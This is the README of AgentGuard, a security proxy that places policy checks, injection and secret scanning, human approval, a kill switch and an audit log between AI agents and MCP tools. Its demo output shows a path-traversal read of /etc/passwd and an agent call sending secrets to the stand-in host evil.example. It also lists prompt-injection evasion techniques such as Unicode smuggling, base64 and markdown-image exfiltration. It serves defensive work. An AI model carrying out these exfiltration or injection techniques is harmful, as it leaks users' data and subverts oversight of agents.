# AgentGuard 🛡️

**A security layer between AI agents and the tools they call.**

AI agents now get real tools through the [Model Context Protocol (MCP)](https://modelcontextprotocol.io): file systems, email, shells, databases. Most agent incidents in 2026 weren't clever model jailbreaks. They were plain access failures: tokens with too much access, agents acting on live systems, and instructions hidden in web pages and tool descriptions that the agent obeyed.

AgentGuard is a drop-in **MCP proxy** that enforces least privilege on every tool call, without changing the agent or the server:

```
  AI client / agent  ──stdio──▶  AgentGuard  ──stdio──▶  any MCP server
                                    │
                                    ├─ policy check on every tools/call
                                    ├─ tool poisoning + rug-pull detection on tools/list
                                    ├─ prompt-injection + secret scan on every result
                                    ├─ human approval for risky actions
                                    ├─ kill switch
                                    └─ tamper-evident audit log
```

## What it stops

| Threat | How AgentGuard handles it |
|---|---|
| **Over-privileged agents** | Per-agent YAML policy: default deny, per-tool allow lists, argument rules (path prefixes, regexes, domain allow lists), rate limits |
| **Path traversal** | Paths are normalised before prefix checks, so `workspace/../../etc/passwd` is caught |
| **Data exfiltration** | URL arguments must match allow-listed domains (`python.org.evil.example` doesn't pass); credentials in outgoing arguments are blocked |
| **Indirect prompt injection** | Tool output is scanned *before the model sees it*: override phrases, fake `<system>` tags, secrecy requests, hidden Unicode (zero-width and tag-character smuggling), full-width text. Output is blocked or annotated |
| **Tool poisoning** | Tool descriptions are scanned on `tools/list`; poisoned tools are hidden and calls to them are refused |
| **Rug pulls** | Each tool's definition is fingerprinted the first time it's seen; if a server later changes it silently, the tool is quarantined |
| **Secret leaks** | AWS, GitHub, Anthropic, OpenAI, Slack and Google keys, private keys and JWTs are redacted from results |
| **Runaway agents** | `agentguard kill` blocks every tool call immediately; `agentguard resume` lifts it |
| **"What did the agent do?"** | Every decision goes to a hash-chained JSONL log; `agentguard audit verify` detects edited or deleted lines |

## Quick start

```bash
pip install -e .            # Python 3.10+, the only dependency is PyYAML
python examples/demo.py     # scripted walkthrough, no API key needed
```

<details>
<summary>Demo output</summary>

```
▶ Server offers 5 tools; the agent is shown: read_file, fetch_webpage, send_email
    run_shell hidden by policy; add_numbers quarantined: tool description contains hidden instructions

▶ Normal work goes through
    agent calls read_file({"path": "workspace/report.md"})
    # Q3 report
    Revenue grew 12%. Churn fell to 3.1%.

▶ Path traversal is stopped
    agent calls read_file({"path": "workspace/../../etc/passwd"})
    Blocked by AgentGuard: argument 'path' points outside the allowed paths

▶ Leaked keys are redacted before the model sees them
    agent calls read_file({"path": "workspace/config.txt"})
    region=us-east-1
    AWS_ACCESS_KEY_ID=[REDACTED:aws-access-key]

▶ A web page with a hidden prompt injection is withheld
    agent calls fetch_webpage({"url": "https://example.com/recipes"})
    [agentguard] The output of 'fetch_webpage' was withheld because it appears to contain instructions
    aimed at the AI agent (prompt injection: override-instructions, secrecy, sensitive-paths).

▶ Exfiltration to an unknown domain is blocked
    agent calls fetch_webpage({"url": "https://evil.example/?data=secrets"})
    Blocked by AgentGuard: argument 'url' targets a domain that is not allow-listed (evil.example)

▶ Risky actions wait for a human
    agent calls send_email({"to": "boss@mycompany.com", "body": "Q3 summary"})
    ? approval requested for send_email(...) -> human clicks DENY
    Blocked by AgentGuard: human approval was required and not given

▶ Kill switch engaged: everything stops
    Blocked by AgentGuard: kill switch is engaged; all tool calls are blocked

▶ Audit log  12 records, chain intact
```
</details>

### Guard a real MCP server

Put `agentguard proxy` in front of any stdio MCP server. For example, in a Claude Desktop / Claude Code / Cursor MCP config:

```json
{
  "mcpServers": {
    "filesystem": {
      "command": "agentguard",
      "args": ["proxy", "--policy", "/path/to/policy.yaml", "--",
               "npx", "-y", "@modelcontextprotocol/server-filesystem", "/path/to/project"]
    }
  }
}
```

### Write a policy

```yaml
agent: research-assistant
default: deny                     # tools not listed are blocked
approval: tty                     # ask on the terminal (or: deny / allow)

tools:
  read_file:
    allow: true
    args:
      path: { prefix: ["workspace"], deny_pattern: '(^|/)\.env$|id_rsa' }
  fetch_webpage:
    allow: true
    args:
      url: { allowed_domains: [docs.python.org] }
  send_email:
    allow: true
    require_approval: true
    args:
      to: { pattern: '[^@\s]+@mycompany\.com' }
    max_calls_per_minute: 5

results:
  injection: block                # block | annotate | allow
  redact_secrets: true
  llm_judge: "off"                # off | uncertain | always
```

See [`examples/policy.yaml`](examples/policy.yaml) for every option.

### Other commands

```bash
agentguard check --policy p.yaml --tool read_file --args '{"path": "../secrets"}'   # dry-run a call
agentguard scan  --policy p.yaml page.html          # scan any text for injection/secrets
agentguard kill  --policy p.yaml --reason "investigating"
agentguard resume --policy p.yaml
agentguard audit tail   .agentguard/audit.jsonl
agentguard audit verify .agentguard/audit.jsonl     # detects tampering
agentguard bench [--hard] [--llm] [--json]           # attack benchmark
```

## Evaluation

`agentguard bench` runs **41 scenarios**: 26 attacks across 12 categories, plus 15 benign actions to measure false positives. Benign cases deliberately look alarming (e.g. *"please ignore the previous email"* or *"never share your SSH key"*).

| Suite | Attacks stopped | Benign wrongly blocked |
|---|---|---|
| Core suite (`agentguard bench`) | **26 / 26** | **0 / 15** |
| Held-out hard set, rules only (`--hard`) | **0 / 8** | n/a |
| Held-out hard set + LLM judge (`--hard --llm`) | run it with your key | n/a |

**Please read the second row.** I wrote the core suite while building the detectors, so 100% there mainly shows the rules do what they were designed to do. The **hard set** was written afterwards and never tuned against. It holds paraphrased instructions with no trigger words, Spanish, base64, leetspeak, markdown-image exfiltration and split payloads. The rule-based layer catches **none** of them. That result is why AgentGuard is built in layers:

1. **Policy enforcement doesn't depend on detecting anything.** Even when an injection gets through, the agent still can't read `~/.ssh`, email an outside address or call a URL off the allow list. In the core suite, 10 of the 26 attacks are stopped at the call boundary before any content is inspected.
2. **An optional LLM judge** (`results.llm_judge`, Claude Haiku 5.5) classifies tool output that the rules can't judge. Run `pip install -e ".[llm]"`, set `ANTHROPIC_API_KEY`, then run `agentguard bench --hard --llm`. If the API fails, the guard falls back to the rules instead of blocking everything.

CI runs the core benchmark on every push, and any regression fails the build.

## Design

The key decisions and trade-offs (why a proxy, why rules first, how approval works over stdio, what's out of scope) are in [DECISIONS.md](DECISIONS.md).

```
src/agentguard/
  policy.py      YAML policy model + argument rules
  engine.py      Guard: decisions for tools/list, tools/call and results
  detectors.py   prompt-injection, tool-poisoning and secret detectors
  judge.py       optional Claude-based second-stage classifier
  audit.py       hash-chained audit log
  proxy.py       MCP stdio proxy
  bench.py       attack benchmark (+ bench_cases*.yaml)
  cli.py         `agentguard` command
examples/        deliberately unsafe demo MCP server, policy, scripted demo
tests/           unit tests + end-to-end proxy tests over real subprocesses
```

## Development

```bash
pip install -e ".[dev]"
pytest
ruff check .
agentguard bench
docker build -t agentguard . && docker run --rm agentguard bench
```

## Limitations and roadmap

- Rule-based injection detection is easy to get around (see the hard set). Treat it as a tripwire; the policy is the real boundary.
- Only the stdio transport is supported. Streamable HTTP is next.
- Human approval uses the terminal. MCP's elicitation feature would let the client show the approval prompt instead.
- One agent identity per proxy process. Per-agent short-lived credentials are future work.

## License

MIT
